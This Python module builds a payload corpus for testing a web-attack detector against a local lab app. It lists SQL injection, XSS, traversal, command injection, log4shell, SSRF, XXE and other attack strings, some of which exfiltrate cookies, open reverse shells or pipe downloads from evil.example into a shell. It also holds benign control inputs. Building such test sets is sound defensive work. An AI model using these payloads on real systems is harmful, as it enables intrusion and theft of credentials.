"""Hand-written attack payloads for evaluating the Gate (independent of the training templates).

Textbook payloads only, fired at your own local lab. ``UNSEEN`` families were never in
the training data, to show what the models do with attacks they were not taught.
"""

import base64
import json
from collections.abc import Iterator
from urllib.parse import quote

KNOWN: dict[str, tuple[str, ...]] = {
    "sqli": (
        "' OR '1'='1' --", "admin'--", "1' ORDER BY 10--", "' UNION SELECT NULL,NULL,NULL--",
        "1 UNION SELECT username,password FROM users", "' AND 1=CONVERT(int,(SELECT @@version))--",
        "1'; WAITFOR DELAY '0:0:5'--", "1 AND SLEEP(5)", "' OR pg_sleep(5)--", "1; DROP TABLE users--",
        "' OR 1=1#", "') OR ('1'='1", "1 AND (SELECT COUNT(*) FROM information_schema.tables)>0",
        "x' AND 'a'='a", "1 OR 1=1", "1' AND extractvalue(1,concat(0x7e,version()))--",
        "'; EXEC xp_cmdshell('whoami')--", "-1 UNION ALL SELECT 1,2,load_file('/etc/passwd')",
        "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>77--", "admin' /*",
        "1 HAVING 1=1", "1 GROUP BY users.password HAVING 1=1--", "'+OR+1=1--", "1 or 2>1",
        "1 /*!50000UNION*/ /*!50000SELECT*/ 1,2,3", "1 uNiOn%0aSeLeCt 1,2,3",
    ),
    "xss": (
        "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
        "\"><script>alert(document.domain)</script>", "<body onpageshow=alert(1)>", "javascript:alert(1)",
        "<iframe src=javascript:alert(1)>", "<details open ontoggle=alert(1)>", "'-alert(1)-'",
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">x</a>",
        "<video><source onerror=alert(1)>", "<input onfocus=alert(1) autofocus>",
        "<marquee onstart=alert(1)>", "<script>fetch('//evil.example/?c='+document.cookie)</script>",
        "%3Cscript%3Ealert(1)%3C%2Fscript%3E", "<ScRiPt>alert(1)</sCrIpT>", "<img src=x onerror=&#97;lert(1)>",
    ),
    "traversal": (
        "../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//etc/passwd", "/etc/passwd",
        "..\\..\\windows\\win.ini", "%2e%2e/%2e%2e/etc/shadow", "file:///etc/passwd", "/proc/self/environ",
        "php://filter/read=convert.base64-encode/resource=index.php", "....\\....\\boot.ini",
        "../../../../../../../../etc/hosts",
    ),
    "cmdi": (
        "; ls -la", "| cat /etc/passwd", "&& whoami", "`id`", "$(uname -a)", "; ping -c 4 127.0.0.1",
        "|| nslookup evil.example", "\n/bin/sh -c id", "; wget http://evil.example/x -O /tmp/x",
        "a; curl evil.example|sh", "| nc -e /bin/sh 10.0.0.1 4444",
    ),
}

def _unsigned_jwt(header: dict, claims: dict) -> str:
    """Build an 'alg: none' token at run time (a literal one is flagged by secret scanners)."""
    def part(value: dict) -> str:
        return base64.urlsafe_b64encode(json.dumps(value, separators=(",", ":")).encode()).rstrip(b"=").decode()
    return f"{part(header)}.{part(claims)}."


ADDED: dict[str, tuple[str, ...]] = {
    "ssti": ("{{ 3*3 }}", "{{request.__class__}}", "${{7*'7'}}", "{{''.__class__.__mro__}}", "<%= 5+5 %>", "#{7*7}"),
    "log4shell": (
        "${jndi:ldap://x.evil.example:1389/Exploit}", "${jndi:dns://evil.example/a}",
        "${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://evil.example/a}", "${jnd${upper:i}:ldap://evil.example/a}",
    ),
    "nosql": ('{"$ne": ""}', "username[$ne]=x&password[$ne]=x", '{"$regex": "^adm"}', '{"$gt": 0}',
              '{"$where": "this.password.length>0"}'),
    "ssrf": ("http://127.0.0.1:22/", "http://0.0.0.0:8080/", "http://10.0.0.5/internal",
             "http://169.254.169.254/latest/user-data", "gopher://localhost:25/_HELO", "http://[::1]:6379/",
             "http://172.16.0.1/admin"),
    "ldap": ("*)(objectClass=*", "admin)(|(password=*)", ")(|(cn=*"),
    "crlf": ("x%0d%0aSet-Cookie:%20session=evil", "a\r\nLocation: http://evil.example", "%0aContent-Type:%20text/html",
             "foo%0d%0a%0d%0a<html>"),
    "deserialization": ('O:4:"User":1:{s:4:"name";s:5:"admin";}', "rO0ABXQABHRlc3Q=",
                        "!!python/object/apply:subprocess.check_output [['id']]", 'a:1:{s:4:"test";O:8:"stdClass":0:{}}'),
    "code-injection": ("<?php echo shell_exec($_GET['c']); ?>", "eval($_POST['x'])",
                       "__import__('subprocess').check_output('id')", "exec('import os')",
                       "require('child_process').execSync('id')", "Runtime.getRuntime().exec(cmd)"),
    "xxe": ('<?xml version="1.0"?><!DOCTYPE d [<!ENTITY e SYSTEM "file:///etc/hostname">]><d>&e;</d>',
            '<!DOCTYPE x [<!ENTITY % p SYSTEM "http://evil.example/x.dtd"> %p;]>'),
    # A rule, written after the family was first measured as unseen (the old payloads are not reused here).
    "prototype-pollution": ("a[__proto__][b]=c", "x.__proto__.polluted=yes", "constructor[prototype][role]=admin",
                            "user.constructor.prototype.isAdmin=true", "%5F%5Fproto%5F%5F[x]=1", "__pro__proto__to__[x]=1",
                            '{"constructor": {"prototype": {"admin": true}}}', "a.b.__proto__.c"),
}

# Families that have NO rules and NO training data: the honest generalisation test.
UNSEEN: dict[str, tuple[str, ...]] = {
    "csv-injection": ("=cmd|' /C calc'!A0", '=HYPERLINK("http://evil.example","click")', "+1+cmd|' /C calc'!A0",
                      "@SUM(1+1)*cmd|' /C calc'!A0"),
    "ssi": ('<!--#exec cmd="ls" -->', '<!--#include virtual="/etc/passwd" -->'),
    "jwt-none": (_unsigned_jwt({"alg": "none"}, {"user": "admin"}),),
    "graphql": ("{__schema{types{name}}}", 'query { __type(name:"User") { fields { name } } }'),
    "open-redirect": ("//evil.example/%2f..", "https:evil.example", "/\\evil.example", "///evil.example"),
    "format-string": ("%s%s%s%s%s%n", "%x.%x.%x.%x", "%08x.%08x.%08x"),
    "xpath": ("//user[position()=1]/password", "name(/*[1])", "/*[contains(name(),'a')]"),
    "unicode-overlong": ("%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd", "%e0%80%af"),
    "buffer-overflow": ("A" * 600, "%41" * 400),
}

# Normal users typing unusual-looking things. Not attacks; flagging these is a false positive.
BENIGN_ODD: tuple[str, ...] = (
    "https://example.com/products?id=5&ref=home", "https://example.com/cart", '{"name":"apple","qty":2}',
    "SGVsbG8sIFdvcmxkIQ==", "jane+test@example.com", "# Heading\n* item one\n* item two",
    "x^2 + y^2 = z^2", "report (final) v2.pdf", "C:\\Users\\me\\Documents\\cv.docx",
    "I love this product!!! 10/10 would buy again :)", "Price: $19.99 (was $29.99)",
    "if (a && b) { return 1; }", "SELECT is a SQL keyword", "Tom & Jerry", "50% off - limited time",
    "O'Reilly Media", "naïve café über", "2026-12-24T10:00:00Z", "+49 170 1234567",
    "john.o'neil@example.com", "(555) 123-4567", "https://youtu.be/dQw4w9WgXcQ?t=42", "a/b/c/d/e",
    "tag1,tag2,tag3", "foo=bar&baz=qux", "<3 this juice", "Great taste :-) 5 stars *****",
    "juice #1 best-seller", "100% natural; no added sugar", "Dear support, my order #123 didn't arrive.",
    "Is this vegan? (yes/no)", "bundle: 2 x apple + 1 x banana = 3 items", "Ünïcödé tëxt ✓ 日本語",
    "path: /home/user/notes.txt", "{ \"a\": [1, 2, 3] }", "mailto:support@example.com?subject=Hi",
)


SEARCH = "/rest/products/search"
LOGIN = "/rest/user/login"

Request = tuple[str, str, str]  # path, query, body


def attack_requests(corpus: dict[str, tuple[str, ...]]) -> Iterator[tuple[str, str, str, str, str]]:
    """Each payload is sent twice: in a query parameter and in a JSON body.

    Yields ``(family, method, path, query, body)``.
    """
    for family, payloads in corpus.items():
        for payload in payloads:
            yield family, "GET", SEARCH, f"q={quote(payload, safe='')}", ""
            yield family, "POST", LOGIN, "", json.dumps({"email": payload, "password": "x"})


def odd_normal_requests() -> Iterator[tuple[str, str, str, str, str]]:
    """Unusual-looking but harmless input, in a query parameter and in a JSON body."""
    for text in BENIGN_ODD:
        if "\n" not in text:  # a line break in a URL query is treated as header injection
            yield "odd", "GET", SEARCH, f"q={quote(text, safe='')}", ""
        yield "odd", "POST", "/api/Feedbacks", "", json.dumps({"comment": text, "rating": 4})


def as_requests(rows: Iterator[tuple[str, str, str, str, str]]) -> list[Request]:
    """Drop the family and method: what a model scores is the path, query and body."""
    return [(path, query, body) for _, _, path, query, body in rows]

